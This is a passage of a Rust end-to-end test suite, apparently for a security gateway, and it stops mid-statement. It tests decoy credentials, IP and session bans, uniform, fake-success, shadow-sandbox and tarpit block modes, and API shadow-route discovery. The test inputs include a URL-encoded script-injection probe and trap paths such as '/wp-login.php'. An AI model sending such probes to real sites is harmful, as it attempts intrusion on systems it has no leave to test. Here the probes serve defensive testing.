    let api = from("192.0.2.78", "application/json");
    let r = send(gw.addr, "POST", "/api/orders", &api, &json).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    // ... and in a request header, also on the exempted routes
    for (path, ip) in [
        ("/hooks/billing", "192.0.2.79"),
        ("/cms/edit", "192.0.2.80"),
    ] {
        let h = [("x-forwarded-for", ip), ("x-api-key", key.as_str())];
        let r = send(gw.addr, "GET", path, &h, "").await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{path}");
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    for ip in ["192.0.2.77", "192.0.2.78", "192.0.2.79", "192.0.2.80"] {
        assert!(bans.contains(ip), "{ip}: {bans}");
    }
    assert_eq!(bans.matches("decoy key").count(), 4, "{bans}");
}

#[tokio::test]
async fn a_cookie_session_is_banned_only_when_its_client_sent_the_key() {
    let gw = decoy_gateway(
        "[[operations]]\nname = \"cart\"\npath = \"/cart\"\naccount = \"cookie:session\"",
    )
    .await;
    let home = send(gw.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    let (link, _, key, _) = read_decoys(&home.body);
    // a script that follows the hidden link with a session cookie: banned by IP only
    // (a third party could have made a browser fetch that link)
    let followed = [
        ("x-forwarded-for", "192.0.2.90"),
        ("cookie", "session=linked"),
    ];
    let r = send(gw.addr, "GET", &link, &followed, "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    // one that sends the key in a header with its session: no page can add that header
    // without a preflight, so the session is banned from every address
    let sent = [
        ("x-forwarded-for", "192.0.2.91"),
        ("cookie", "session=sent-key"),
        ("x-api-key", key.as_str()),
    ];
    let r = send(gw.addr, "GET", "/api/items", &sent, "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let elsewhere =
        |session: &'static str| [("x-forwarded-for", "198.51.100.92"), ("cookie", session)];
    let r = send(gw.addr, "GET", "/cart", &elsewhere("session=sent-key"), "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);
    let r = send(gw.addr, "GET", "/cart", &elsewhere("session=linked"), "").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
}

#[tokio::test]
async fn compressed_large_streamed_and_api_responses_are_untouched() {
    let gw = decoy_gateway("").await;
    let html = [("accept", "text/html")];
    let r = send(gw.addr, "GET", "/gz", &[("accept-encoding", "gzip")], "").await;
    assert_eq!(r.headers["content-encoding"], "gzip");
    assert!(!r.body.contains("hidden"), "{}", r.body);
    let r = send(gw.addr, "GET", "/big", &html, "").await;
    assert_eq!(r.body.len(), "<!doctype html><body></body>".len() + 10_000);
    assert_eq!(
        r.headers["content-length"],
        r.body.len().to_string().as_str()
    );
    let r = send(gw.addr, "GET", "/stream", &html, "").await;
    assert_eq!(
        r.body.len(),
        "<!doctype html><body></body>".len() + 6000,
        "streamed on"
    );
    assert!(!r.body.contains("hidden"));
    let r = send(gw.addr, "GET", "/api/items", &[], "").await;
    assert_eq!(r.body, "{\"items\":[\"</body>\"]}");
    // a short streamed page is complete within the cap: it gets the decoys and a length
    let r = send(gw.addr, "GET", "/stream-small", &html, "").await;
    assert!(r.body.contains(" rel=\"nofollow\""), "{}", r.body);
    assert_eq!(
        r.headers["content-length"],
        r.body.len().to_string().as_str()
    );
    // without [deception], nothing changes
    let plain = start_gateway_for(start_site().await, "").await;
    let r = send(plain.addr, "GET", "/", &html, "").await;
    assert_eq!(r.body, SITE_HOME);
    let r = send(plain.addr, "GET", "/robots.txt", &[], "").await;
    assert_eq!(r.body, "User-agent: *\nDisallow: /private/\n");
}

// ---- [block_response] ----

/// One chunk, then nothing: a body that hangs halfway.
struct Stall(Option<Bytes>);

impl hyper::body::Body for Stall {
    type Data = Bytes;
    type Error = Infallible;
    fn poll_frame(
        self: std::pin::Pin<&mut Self>,
        _: &mut std::task::Context<'_>,
    ) -> std::task::Poll<Option<Result<hyper::body::Frame<Bytes>, Infallible>>> {
        match self.get_mut().0.take() {
            Some(b) => std::task::Poll::Ready(Some(Ok(hyper::body::Frame::data(b)))),
            None => std::task::Poll::Pending,
        }
    }
}

/// A sandbox for `shadow` mode: answers with `sandbox <method> <target> cookie=…
/// authorization=…` (what it received, `-` for none). `/hang…` never answers; `/stall…`
/// sends its headers and part of its body, then nothing.
async fn start_sandbox() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|req: Request<hyper::body::Incoming>| async move {
                    if req.uri().path().starts_with("/hang") {
                        tokio::time::sleep(Duration::from_secs(3600)).await;
                    }
                    let path = req.uri().path();
                    if path.starts_with("/stall") {
                        let mut r = Response::new(Stall(Some(Bytes::from("<p>half"))).boxed());
                        if !path.starts_with("/stall-chunked") {
                            r.headers_mut()
                                .insert("content-length", "100".parse().unwrap());
                        }
                        return Ok::<_, Infallible>(r);
                    }
                    if let Some(kib) = [("/big", 400), ("/huge", 600)]
                        .iter()
                        .find_map(|(p, n)| path.starts_with(p).then_some(*n))
                    {
                        let body = Bytes::from(vec![b'x'; kib * 1024]);
                        return Ok::<_, Infallible>(Response::new(Full::new(body).boxed()));
                    }
                    let seen = |h: &str| {
                        (req.headers().get(h))
                            .map_or("-".to_string(), |v| v.to_str().unwrap().to_string())
                    };
                    if path.starts_with("/echo-origin") {
                        let body = format!("sandbox origin={}", seen("x-origin-auth"));
                        return Ok::<_, Infallible>(Response::new(
                            Full::new(Bytes::from(body)).boxed(),
                        ));
                    }
                    let body = format!(
                        "sandbox {} {} cookie={} authorization={} x-api-token={} x-auth-token={}",
                        req.method(),
                        req.uri(),
                        seen("cookie"),
                        seen("authorization"),
                        seen("x-api-token"),
                        seen("x-auth-token")
                    );
                    // what a copy of the app sends: cacheable, and a fresh session
                    let mut r = Response::new(Full::new(Bytes::from(body)).boxed());
                    for (k, v) in [
                        ("cache-control", "public, max-age=600"),
                        ("expires", "Thu, 01 Jan 2099 00:00:00 GMT"),
                        ("etag", "\"sandbox-1\""),
                        ("last-modified", "Wed, 01 Jan 2025 00:00:00 GMT"),
                        ("surrogate-control", "max-age=600"),
                        ("cdn-cache-control", "max-age=600"),
                        ("vary", "Accept-Encoding"),
                        ("set-cookie", "session=sandbox; Path=/; HttpOnly"),
                    ] {
                        r.headers_mut().insert(k, v.parse().unwrap());
                    }
                    Ok::<_, Infallible>(r)
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

const XSS: &str = "?q=%3Cscript%3Ealert(1)%3C/script%3E";

/// Header names (without `date`), sorted.
fn header_names(h: &hyper::HeaderMap) -> Vec<String> {
    let mut v: Vec<String> = h
        .keys()
        .map(|k| k.to_string())
        .filter(|k| k != "date")
        .collect();
    v.sort();
    v
}

async fn log_lines(path: &std::path::Path, n: usize) -> Vec<serde_json::Value> {
    for _ in 0..100 {
        let text = std::fs::read_to_string(path).unwrap_or_default();
        // complete lines only: the writer may be in the middle of the next one
        let complete = text.rfind('\n').map_or("", |i| &text[..=i]);
        if complete.lines().count() >= n {
            return complete
                .lines()
                .map(|l| serde_json::from_str(l).unwrap())
                .collect();
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("fewer than {n} decision-log lines in {}", path.display());
}

#[tokio::test]
async fn uniform_blocks_look_the_same_whatever_the_layer() {
    let dir = std::env::temp_dir().join(format!("pg_gw_uniform_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway(&format!(
        "[block_response]\nmode = \"uniform\"\n[protocol]\nmax_url_bytes = 300\nrestricted_extensions = [\".bak\"]\n[traps]\npaths = [\"/wp-login.php\"]\n[[rate_limits]]\nname = \"one\"\npath = \"/limited\"\nrequests = 1\nper_secs = 60\n[log]\ndecisions = \"{}\"",
        log.display()
    ))
    .await;
    let long = format!("/search?q={}", "a".repeat(400));
    let mut seen = Vec::new();
    for (accept, net) in [
        ("application/json", "203.0.113"),
        ("text/html", "198.51.100"),
    ] {
        let mut answers = Vec::new();
        for (n, path) in [
            (1, format!("/s{XSS}")),     // waf
            (2, "/backup.bak".into()),   // protocol, 403
            (3, long.clone()),           // protocol, 414
            (4, "/wp-login.php".into()), // trap
            (5, "/limited".into()),      // rate limit: the second request, 429
        ] {
            let ip = format!("{net}.{n}");
            let h = [("accept", accept), ("x-forwarded-for", ip.as_str())];
            if n == 5 {
                assert_eq!(
                    send(gw.addr, "GET", &path, &h, "").await.status,
                    StatusCode::OK
                );
            }
            let r = send(gw.addr, "GET", &path, &h, "").await;
            answers.push((r.status, header_names(&r.headers), r.body.len()));
            seen.push(r.body);
        }
        for a in &answers {
            assert_eq!(a, &answers[0], "{accept}: {answers:?}");
        }
        assert_eq!(answers[0].0, StatusCode::FORBIDDEN);
        assert!(!answers[0].1.contains(&"retry-after".to_string()));
    }
    assert!(seen[0].contains("\"blocked\"") && seen[5].contains("Access denied"));
    // the log keeps the real layer and decided status
    let lines = log_lines(&log, 10).await;
    let blocks: Vec<(String, u64, String)> = lines
        .iter()
        .filter(|v| {
            v["pattern_guard"]["enforced"] == true && v["pattern_guard"]["action"] == "block"
        })
        .map(|v| {
            (
                v["pattern_guard"]["layer"].as_str().unwrap().to_string(),
                v["http"]["status"].as_u64().unwrap(),
                v["pattern_guard"]["response_mode"]
                    .as_str()
                    .unwrap()
                    .to_string(),
            )
        })
        .collect();
    for want in [
        ("waf", 403),
        ("protocol", 403),
        ("protocol", 414),
        ("trap", 403),
        ("rate_limit", 429),
    ] {
        let n = blocks
            .iter()
            .filter(|(l, s, m)| (l.as_str(), *s) == want && m == "uniform")
            .count();
        assert_eq!(n, 2, "{want:?} in {blocks:?}");
    }
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_block_responses_total{mode=\"uniform\"} 10"),
        "{m}"
    );
}

#[tokio::test]
async fn standard_layers_keep_their_own_answer() {
    let gw = start_gateway(
        "[block_response]\nmode = \"uniform\"\nstandard_layers = [\"rate_limit\"]\n[[rate_limits]]\nname = \"one\"\npath = \"/limited\"\nrequests = 1\nper_secs = 60\n",
    )
    .await;
    send(gw.addr, "GET", "/limited", &[], "").await;
    let r = send(gw.addr, "GET", "/limited", &[], "").await;
    assert_eq!(r.status, StatusCode::TOO_MANY_REQUESTS);
    assert!(r.headers.contains_key("retry-after"));
    let r = send(
        gw.addr,
        "GET",
        &format!("/s{XSS}"),
        &[("x-forwarded-for", "198.51.100.9")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_block_responses_total{mode=\"standard\"} 1"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_block_responses_total{mode=\"uniform\"} 1"),
        "{m}"
    );
}

#[tokio::test]
async fn fake_success_answers_a_plausible_200_and_detect_mode_is_unaffected() {
    let gw = start_gateway("[block_response]\nmode = \"fake_success\"\n").await;
    let r = send(
        gw.addr,
        "GET",
        &format!("/s{XSS}"),
        &[("accept", "text/html")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(
        r.headers["content-type"]
            .to_str()
            .unwrap()
            .starts_with("text/html")
    );
    assert!(
        r.body.starts_with("<!doctype html>") && !r.body.contains("denied"),
        "{}",
        r.body
    );
    assert_eq!(r.headers["x-content-type-options"], "nosniff");
    assert_eq!(r.headers["cache-control"], "no-store");
    let json = [
        ("accept", "application/json"),
        ("x-forwarded-for", "198.51.100.20"),
    ];
    let r = send(gw.addr, "GET", &format!("/api/orders{XSS}"), &json, "").await;
    assert_eq!((r.status, r.body.as_str()), (StatusCode::OK, "[]"));
    let r = send(gw.addr, "GET", &format!("/api/orders/17{XSS}"), &json, "").await;
    assert_eq!(r.body, "{}");
    let form = [
        ("x-forwarded-for", "198.51.100.21"),
        ("content-type", "application/x-www-form-urlencoded"),
    ];
    let r = send(
        gw.addr,
        "POST",
        "/api/orders",
        &form,
        "note=%3Cscript%3Ealert(1)%3C/script%3E",
    )
    .await;
    assert_eq!((r.status, r.body.as_str()), (StatusCode::OK, "{}"));
    // a challenge is still a challenge
    let gw2 = start_gateway(
        "[block_response]\nmode = \"fake_success\"\n[access]\nchallenge = [\"198.51.100.0/24\"]\n",
    )
    .await;
    let r = send(
        gw2.addr,
        "GET",
        "/",
        &[("x-forwarded-for", "198.51.100.30")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body.contains("challenge_required"));
    // detect mode never answers for the app
    let detect =
        start_gateway("mode = \"detect\"\n[block_response]\nmode = \"fake_success\"\n").await;
    let r = send(detect.addr, "GET", &format!("/s{XSS}"), &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(r.body.starts_with("upstream GET /s"), "{}", r.body);
    let m = send(detect.admin, "GET", "/metrics", &[], "").await.body;
    assert!(!m.contains("pattern_guard_block_responses_total{"), "{m}");
}

#[tokio::test]
async fn shadow_mode_sends_blocks_to_the_sandbox() {
    let sandbox = start_sandbox().await;
    let identities = "[[operations]]\nname = \"api\"\npath = \"/api/\"\naccount = \"header:x-api-token\"\n[[operations]]\nname = \"keys\"\npath = \"/keys/\"\naccount = \"query:api_key\"\n[[logins]]\nname = \"login\"\npath = \"/login\"\naccount = \"form:username\"\n";
    let gw = start_gateway(&format!(
        "{identities}[block_response]\nmode = \"shadow\"\nshadow_upstream = \"http://{sandbox}\"\n"
    ))
    .await;
    let r = send(gw.addr, "GET", &format!("/s{XSS}"), &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(r.body.starts_with("sandbox GET /s?q="), "{}", r.body);
    // no cache may keep the honeypot's page, and its session cookie never replaces the
    // real one of a person blocked by mistake
    assert_eq!(r.headers["cache-control"], "no-store");
    for h in [
        "expires",
        "etag",
        "last-modified",
        "surrogate-control",
        "cdn-cache-control",
        "vary",
        "set-cookie",
    ] {
        assert!(!r.headers.contains_key(h), "{h}: {:?}", r.headers);
    }
    assert_eq!(
        r.headers["content-length"],
        r.body.len().to_string().as_str()
    );
    // someone blocked by mistake doesn't hand their session or keys to the honeypot
    let creds = [
        ("x-forwarded-for", "198.51.100.41"),
        ("cookie", "session=real"),
        ("authorization", "Bearer real-token"),
        ("x-api-token", "real-key"),
        ("x-auth-token", "real-auth"),
    ];
    let target = format!("/s{XSS}&api_key=real-query-key&x=1");
    let r = send(gw.addr, "GET", &target, &creds, "").await;
    assert!(
        r.body
            .ends_with("&x=1 cookie=- authorization=- x-api-token=- x-auth-token=-"),
        "{}",
        r.body
    );
    assert!(!r.body.contains("real-query-key"), "{}", r.body);
    // a blocked login never reaches it: its body holds the password
    let form = [
        ("x-forwarded-for", "198.51.100.42"),
        ("content-type", "application/x-www-form-urlencoded"),
    ];
    let login = "username=bob&password=%3Cscript%3Ealert(1)%3C%2Fscript%3E";
    let r = send(gw.addr, "POST", "/login", &form, login).await;
    assert_eq!((r.status, r.body.as_str()), (StatusCode::OK, "{}"));
    // shadow_forward_credentials = true: all of it goes, and the sandbox's cookie comes back
    let forwarding = start_gateway(&format!(
        "{identities}[block_response]\nmode = \"shadow\"\nshadow_upstream = \"http://{sandbox}\"\nshadow_forward_credentials = true\n"
    ))
    .await;
    let r = send(forwarding.addr, "GET", &target, &creds, "").await;
    assert!(
        r.body.ends_with(
            "api_key=real-query-key&x=1 cookie=session=real authorization=Bearer real-token x-api-token=real-key x-auth-token=real-auth"
        ),
        "{}",
        r.body
    );
    assert!(r.headers.contains_key("set-cookie"));
    assert_eq!(r.headers["cache-control"], "no-store");
    let r = send(forwarding.addr, "POST", "/login", &form, login).await;
    assert!(r.body.starts_with("sandbox POST /login"), "{}", r.body);
    let r = send(
        gw.addr,
        "GET",
        "/fine",
        &[("x-forwarded-for", "198.51.100.40")],
        "",
    )
    .await;
    assert!(
        r.body.starts_with("upstream GET /fine"),
        "clean traffic goes to the app"
    );
    // no sandbox, or one that is down: fake_success
    let down = start_gateway(
        "[block_response]\nmode = \"shadow\"\nshadow_upstream = \"http://127.0.0.1:1\"\n",
    )
    .await;
    let r = send(down.addr, "GET", &format!("/s{XSS}"), &[], "").await;
    assert_eq!((r.status, r.body.as_str()), (StatusCode::OK, "{}"));
    let none = start_gateway("[block_response]\nmode = \"shadow\"\n").await;
    let r = send(none.addr, "GET", &format!("/s{XSS}"), &[], "").await;
    assert_eq!((r.status, r.body.as_str()), (StatusCode::OK, "{}"));
    let m = send(down.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_block_responses_total{mode=\"fake_success\"} 1"),
        "{m}"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    for line in [
        "pattern_guard_block_responses_total{mode=\"shadow\"} 2",
        "pattern_guard_block_responses_total{mode=\"fake_success\"} 1",
        "pattern_guard_shadow_active 0",
    ] {
        assert!(m.contains(line), "{line}: {m}");
    }
}

#[tokio::test]
async fn the_origin_secret_never_reaches_the_shadow_sandbox() {
    let sandbox = start_sandbox().await;
    let secret = "0123456789abcdef0123456789abcdef";
    let gw = start_gateway(&format!(
        "[origin_auth]\nenabled = true\nsecret = \"{secret}\"\n[block_response]\nmode = \"shadow\"\nshadow_upstream = \"http://{sandbox}\"\nshadow_forward_credentials = true\n"
    ))
    .await;
    // a blocked request goes to the sandbox without the secret, even when the client's
    // credentials are forwarded to it
    let r = send(gw.addr, "GET", &format!("/echo-origin{XSS}"), &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert_eq!(r.body, "sandbox origin=-");
    // an allowed one still gets it at the application
    let r = send(gw.addr, "GET", "/echo-origin", &[], "").await;
    assert_eq!(r.body, format!("origin={secret}"));
}

#[tokio::test]
async fn a_shadow_sandbox_is_capped_and_cannot_hold_a_request() {
    let sandbox = start_sandbox().await;
    let gw = start_gateway(&format!(
        "[block_response]\nmode = \"shadow\"\nshadow_upstream = \"http://{sandbox}\"\nshadow_max = 1\nshadow_timeout_secs = 0.5\n"
    ))
    .await;
    let timed = |path: &'static str, ip: &'static str, wait_ms: u64| async move {
        tokio::time::sleep(Duration::from_millis(wait_ms)).await;
        let started = std::time::Instant::now();
        let h = [("x-forwarded-for", ip), ("accept", "application/json")];
        let r = send(gw.addr, "GET", &format!("{path}{XSS}"), &h, "").await;
        (started.elapsed(), r.status, r.body)
    };
    let metric = |name: &'static str| async move {
        let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
        let line = m.lines().find(|l| l.starts_with(name)).map(str::to_string);
        line.and_then(|l| l.rsplit(' ').next()?.parse::<u64>().ok())
            .unwrap_or(0)
    };
    // a sandbox that never answers holds the only slot until the timeout: fake_success;
    // a block meanwhile gets fake_success at once (it keeps the deception, costs nothing)
    let (hung, over) = tokio::join!(
        timed("/hang", "198.51.100.60", 0),
        timed("/s", "198.51.100.61", 150)
    );
    assert!(hung.0 >= Duration::from_millis(450), "{hung:?}");
    assert!(hung.0 < Duration::from_secs(3), "bounded: {hung:?}");
    assert_eq!((hung.1, hung.2.as_str()), (StatusCode::OK, "{}"));
    assert!(over.0 < Duration::from_millis(300), "{over:?}");
    assert_eq!((over.1, over.2.as_str()), (StatusCode::OK, "{}"));
    // the slot is given back
    let again = timed("/s", "198.51.100.62", 0).await;
    assert!(again.2.starts_with("sandbox GET /s?q="), "{}", again.2);
    // a sandbox that hangs halfway through its body, with a length or chunked, or sends
    // too much: the client never sees a page cut short, it gets fake_success
    for (path, ip) in [
        ("/stall", "198.51.100.63"),
        ("/stall-chunked", "198.51.100.64"),
        ("/huge", "198.51.100.65"),
    ] {
        let (took, status, body) = timed(path, ip, 0).await;
        assert_eq!((status, body.as_str()), (StatusCode::OK, "{}"), "{path}");
        assert!(took < Duration::from_secs(3), "{path}: {took:?}");
    }
    let (_, status, body) = timed("/big", "198.51.100.66", 0).await;
    assert_eq!((status, body.len()), (StatusCode::OK, 400 * 1024));
    // a client that stops reading a large answer doesn't keep the slot
    let shadowed = metric("pattern_guard_block_responses_total{mode=\"shadow\"}").await;
    let mut slow = tokio::net::TcpStream::connect(gw.addr).await.unwrap();
    let request = format!(
        "GET /big{XSS} HTTP/1.1\r\nhost: x\r\nx-forwarded-for: 198.51.100.67\r\naccept: application/json\r\n\r\n"
    );
    tokio::io::AsyncWriteExt::write_all(&mut slow, request.as_bytes())
        .await
        .unwrap();
    let mut answered = false;
    for _ in 0..300 {
        if metric("pattern_guard_block_responses_total{mode=\"shadow\"}").await > shadowed {
            answered = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(answered, "the slow reader's request was answered");
    assert_eq!(metric("pattern_guard_shadow_active").await, 0);
    let next = timed("/s", "198.51.100.68", 0).await;
    assert!(next.2.starts_with("sandbox GET /s?q="), "{}", next.2);
    drop(slow);
    assert_eq!(
        metric("pattern_guard_block_responses_total{mode=\"fake_success\"}").await,
        5
    );
    assert_eq!(
        metric("pattern_guard_block_responses_total{mode=\"standard\"}").await,
        0
    );
}

#[tokio::test]
async fn a_tarpit_is_slow_and_capped() {
    let gw =
        start_gateway("[block_response]\nmode = \"tarpit\"\ntarpit_secs = 0.6\ntarpit_max = 1\n")
            .await;
    let timed = |ip: &'static str| async move {
        let started = std::time::Instant::now();
        let r = send(
            gw.addr,
            "GET",
            &format!("/s{XSS}"),
            &[("x-forwarded-for", ip)],
            "",
        )
        .await;
        (started.elapsed(), r.status, r.body.len())
    };
    let (a, b) = tokio::join!(timed("198.51.100.50"), timed("198.51.100.51"));
    let (slow, fast) = if a.0 > b.0 { (a, b) } else { (b, a) };
    assert!(slow.0 >= Duration::from_millis(500), "{slow:?}");
    assert!(
        fast.0 < Duration::from_millis(400),
        "over the cap: at once ({fast:?})"
    );
    assert_eq!((slow.1, slow.2), (fast.1, fast.2), "the same answer");
    assert_eq!(slow.1, StatusCode::FORBIDDEN);
    // the slot is given back
    let again = timed("198.51.100.52").await;
    assert!(again.0 >= Duration::from_millis(500), "{again:?}");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_block_responses_total{mode=\"tarpit\"} 2"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_block_responses_total{mode=\"uniform\"} 1"),
        "{m}"
    );
    assert!(m.contains("pattern_guard_tarpit_active 0"), "{m}");
}

// ------------------------------------------------------------------ API discovery

/// An API application that answers 200 with JSON for every path (like a single-page app's
/// fallback), 404 under `/missing`, 401 under `/auth-first/` without credentials (it checks
/// them before it routes), and records with sensitive-looking data under `/api/cards` and
/// `/api/orders`.
async fn start_api_upstream() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|req: Request<hyper::body::Incoming>| async move {
                    let path = req.uri().path().to_string();
                    let authed = req.headers().contains_key("authorization");
                    let (status, body) = if path.starts_with("/missing") {
                        (StatusCode::NOT_FOUND, r#"{"error":"not found"}"#)
                    } else if path.starts_with("/auth-first/") && !authed {
                        (StatusCode::UNAUTHORIZED, r#"{"error":"unauthorized"}"#)
                    } else if path.starts_with("/api/cards/") {
                        (
                            StatusCode::OK,
                            r#"{"id": 7, "card": {"number": "4111 1111 1111 1111", "brand": "visa"}, "owner": {"name": "Jane"}}"#,
                        )
                    } else if path.starts_with("/api/accounts/") {
                        (
                            StatusCode::OK,
                            r#"{"bank_account": "DE89370400440532013000", "primaryAccountNumber": "4111111111111111"}"#,
                        )
                    } else if path.starts_with("/api/orders/") {
                        // an order number that passes the Luhn check by chance
                        (
                            StatusCode::OK,
                            r#"{"id": 5, "order_number": "4000000000000002", "total": 12.5, "request_id": "123e4567-e89b-12d3-a456-426614174000"}"#,
                        )
                    } else {
                        (StatusCode::OK, r#"{"ok": true}"#)
                    };
                    let mut r = Response::new(Full::new(Bytes::from(body)));
                    *r.status_mut() = status;
                    r.headers_mut()
                        .insert("content-type", "application/json".parse().unwrap());
                    Ok::<_, Infallible>(r)
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

/// A gateway in detect mode in front of [`start_api_upstream`], with `extra` config and a
/// decision log in `dir`.
async fn start_api_gateway(dir: &std::path::Path, extra: &str) -> (Gw, std::path::PathBuf) {
    let up = start_api_upstream().await;
    let log = dir.join("decisions.jsonl");
    let toml = format!(
        "upstream = \"http://{up}\"\nmode = \"detect\"\n{extra}\n[log]\ndecisions = {:?}\n[client_ip]\ntrusted_proxies = [\"127.0.0.1\"]\n",
        log.display().to_string()
    );
    let cfg = GatewayConfig::from_toml_str(&toml).unwrap();
    let state = pattern_guard_gateway::build_state(cfg).unwrap();
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let al = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let admin = al.local_addr().unwrap();
    pattern_guard_gateway::start_background(&state, Some(al)).unwrap();
    tokio::spawn(pattern_guard_gateway::serve(state.clone(), l));
    (Gw { addr, admin, state }, log)
}

fn test_dir(name: &str) -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("pg-e2e-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// The decision-log lines, once at least `n` of them satisfy `pred` (waits up to 3 s).
async fn log_lines_where(
    log: &std::path::Path,
    n: usize,
    pred: impl Fn(&serde_json::Value) -> bool,
) -> Vec<serde_json::Value> {
    let lines = || -> Vec<serde_json::Value> {
        std::fs::read_to_string(log)
            .unwrap_or_default()
            .lines()
            .filter_map(|l| serde_json::from_str(l).ok())
            .collect()
    };
    wait_for("decision-log lines", || {
        lines().iter().filter(|v| pred(v)).count() >= n
    })
    .await;
    lines()
}

fn inventory_route(inv: &serde_json::Value, route: &str) -> serde_json::Value {
    inv["routes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["route"] == route)
        .unwrap_or_else(|| panic!("{route} in {inv}"))
        .clone()
}

#[tokio::test]
async fn api_discovery_reports_shadow_apis_and_changes_and_exports_a_draft() {
    let dir = test_dir("discovery");
    let spec = dir.join("openapi.yaml");
    std::fs::write(
        &spec,
        "openapi: 3.0.3\ninfo: {title: shop, version: '1'}\npaths:\n  /api/orders/{id}:\n    get:\n      parameters:\n        - {name: id, in: path, required: true, schema: {type: integer}}\n        - {name: page, in: query, schema: {type: integer}}\n  /api/legacy:\n    get: {}\n",
    )
    .unwrap();
    let extra = format!("[api]\nspec = {:?}\n", spec.display().to_string());
    let (gw, log) = start_api_gateway(&dir, &extra).await;
    let client = ("x-forwarded-for", "198.51.100.20");
    let second = ("x-forwarded-for", "198.51.100.21");
    let third = ("x-forwarded-for", "198.51.100.22");
    let json = ("content-type", "application/json");
    let bearer = ("authorization", "Bearer abc");
    // undocumented routes are shadow APIs once three clients used them; a documented one is
    // confirmed by its first use
    let mut reqs = vec![("GET", "/api/orders/5?page=2", vec![client], "")];
    for c in [client, second, third] {
        reqs.push(("GET", "/api/internal/export", vec![c], ""));
    }
    reqs.push(("GET", "/missing", vec![client], ""));
    reqs.push(("GET", "/api/orders/6?page=1&debug=1", vec![client], ""));
    for c in [client, second, third] {
        reqs.push((
            "POST",
            "/api/v2/carts",
            vec![c, json, bearer],
            r#"{"sku": "A-1", "qty": 2}"#,
        ));
    }
    for (method, path, headers, body) in reqs {
        let r = send(gw.addr, method, path, &headers, body).await;
        assert_ne!(r.status, StatusCode::FORBIDDEN, "alerts never block");
    }

    // shadow APIs and the change, each once, as their own event lines
    let is_api = |v: &serde_json::Value| v["event_type"] == "api";
    let lines = log_lines_where(&log, 3, is_api).await;
    let api: Vec<&serde_json::Value> = lines.iter().filter(|v| is_api(v)).collect();
    assert_eq!(api.len(), 3, "{api:?}");
    let kinds: Vec<(&str, &str)> = api
        .iter()
        .map(|v| {
            let a = &v["pattern_guard"]["api"];
            (a["kind"].as_str().unwrap(), a["route"].as_str().unwrap())
        })
        .collect();
    assert!(kinds.contains(&("shadow", "GET /api/internal/export")));
    assert!(kinds.contains(&("shadow", "POST /api/v2/carts")));
    let change = api
        .iter()
        .find(|v| v["pattern_guard"]["api"]["kind"] == "change")
        .unwrap();
    let a = &change["pattern_guard"]["api"];
    assert_eq!(
        (a["param"].as_str(), a["in"].as_str()),
        (Some("debug"), Some("query"))
    );
    assert_eq!(a["type"], "integer");
    assert_eq!(a["spec_path"], "/api/orders/{id}");
    assert_eq!(change["src_ip"], "198.51.100.20");
    assert!(change["pattern_guard"]["request_id"].is_string());
    assert!(change["http"].get("url").is_none(), "no values, no URL");
    assert!(!lines.iter().any(|v| v.to_string().contains("/missing")));

    // the inventory says how each route compares with the spec
    let inv: serde_json::Value =
        serde_json::from_str(&send(gw.admin, "GET", "/inventory", &[], "").await.body).unwrap();
    let orders = inventory_route(&inv, "GET /api/orders/{n}");
    assert_eq!(orders["spec"]["status"], "documented");
    assert_eq!(orders["spec"]["path"], "/api/orders/{id}");
    assert_eq!(orders["params"][0]["name"], "debug");
    assert_eq!(orders["params"][1]["name"], "page");
    assert_eq!(orders["params"][1]["type"], "integer");
    let export = inventory_route(&inv, "GET /api/internal/export");
    assert_eq!(export["spec"]["status"], "shadow");
    // a 404 is no evidence: it adds no route at all
    let has = |route: &str| {
        inv["routes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|r| r["route"] == route)
    };
    assert!(!has("GET /missing"));
    assert_eq!(
